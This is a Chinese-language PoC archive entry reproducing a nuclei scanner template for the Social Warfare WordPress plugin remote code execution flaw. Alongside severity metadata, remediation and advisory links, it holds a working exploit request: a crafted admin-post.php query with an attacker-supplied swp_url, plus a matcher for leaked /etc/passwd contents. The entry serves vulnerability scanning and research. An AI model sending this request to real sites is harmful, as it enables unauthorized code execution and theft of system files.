---
title: 'wp-social-warfare-rce: Social Warfare <= 3.5.2 - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: warfareplugins
product: Social Warfare
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-social-warfare-rce.yaml
biupoc_url: https://poc.biu.life/ti/lZFdcaQ25b41FAXcB2ZGFtgBxN8foUMvccE8ADkvRi8wEATJH7NqTHvsjG0MvDIuUMHGm7GdiTd-GvtT2nicHc3IYdCSNNTp6FduP74UKGRJOVwm5rM
references:
- https://www.exploit-db.com/exploits/52346
- https://wpscan.com/vulnerability/7b412469-cc03-4899-b397-38580ced5618/
- https://github.com/hash3liZer/CVE-2019-9978
- https://unit42.paloaltonetworks.com/exploits-in-the-wild-for-wordpress-social-warfare-plugin-cve-2019-9978/
- https://www.exploit-db.com/exploits/46794
- https://nvd.nist.gov/vuln/detail/CVE-2019-9978
- https://www.wordfence.com/blog/2019/03/recent-social-warfare-vulnerability-allowed-remote-code-execution/
- https://nvd.nist.gov/vuln/detail/CVE-2021-4434
- https://patchstack.com/database/wordpress/plugin/social-warfare/vulnerability/wordpress-social-warfare-plugin-3-5-2-unauthenticated-remote-code-execution-rce-vulnerability
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/social-warfare/social-warfare-352-remote-code-execution
---

# wp-social-warfare-rce: Social Warfare <= 3.5.2 - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/lZFdcaQ25b41FAXcB2ZGFtgBxN8foUMvccE8ADkvRi8wEATJH7NqTHvsjG0MvDIuUMHGm7GdiTd-GvtT2nicHc3IYdCSNNTp6FduP74UKGRJOVwm5rM) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Social Warfare
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Unauthenticated remote code execution has been discovered in functionality that handles settings import.

## PoC

```yaml
id: wp-social-warfare-rce

info:
  name: Social Warfare <= 3.5.2 - Remote Code Execution
  author: theamanrawat
  severity: critical
  description: |
    Unauthenticated remote code execution has been discovered in functionality that handles settings import.
  remediation: Fixed in version 3.5.3
  reference:
    - https://wpscan.com/vulnerability/9259
    - https://wordpress.org/plugins/social-warfare/
  classification:
    cpe: cpe:2.3:a:warfareplugins:social_warfare:*:*:*:*:wordpress:*:*:*
  metadata:
    verified: true
    max-request: 1
    vendor: warfareplugins
    product: social_warfare
    publicwww-query: "/wp-content/plugins/social-warfare/"
  tags: wordpress,wpscan,wp-plugin,wp,social-warfare,rce,vuln

http:
  - raw:
      - |
        GET /wp-admin/admin-post.php?swp_debug=load_options&swp_url={{path}} HTTP/1.1
        Host: {{Hostname}}

    payloads:
      path: helpers/payloads/wp-social-warfare-rce.txt

    matchers-condition: and
    matchers:
      - type: regex
        part: body
        regex:
          - 'root:.*:0:0:'

      - type: word
        part: body
        words:
          - 'No changes made'

      - type: status
        status:
          - 500
# digest: 4a0a00473045022100b6f70dcdf81048f84f63ff3d255d8a63d3d746902296af8f6fcd73e9e6a67cf5022068e2fc8523ec48baef34d2619c0361ceab239a1c09cb0a72df188e700eebe76d:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wp-social-warfare-rce-social-warfare-3-5-2-remote-code-execution.yaml`](../../pocs/2025/2025_wp-social-warfare-rce-social-warfare-3-5-2-remote-code-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-social-warfare-rce.yaml
- https://www.exploit-db.com/exploits/52346
- https://wpscan.com/vulnerability/7b412469-cc03-4899-b397-38580ced5618/
- https://github.com/hash3liZer/CVE-2019-9978
- https://unit42.paloaltonetworks.com/exploits-in-the-wild-for-wordpress-social-warfare-plugin-cve-2019-9978/
- https://www.exploit-db.com/exploits/46794
- https://nvd.nist.gov/vuln/detail/CVE-2019-9978
- https://www.wordfence.com/blog/2019/03/recent-social-warfare-vulnerability-allowed-remote-code-execution/
- https://nvd.nist.gov/vuln/detail/CVE-2021-4434
- https://patchstack.com/database/wordpress/plugin/social-warfare/vulnerability/wordpress-social-warfare-plugin-3-5-2-unauthenticated-remote-code-execution-rce-vulnerability
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/social-warfare/social-warfare-352-remote-code-execution
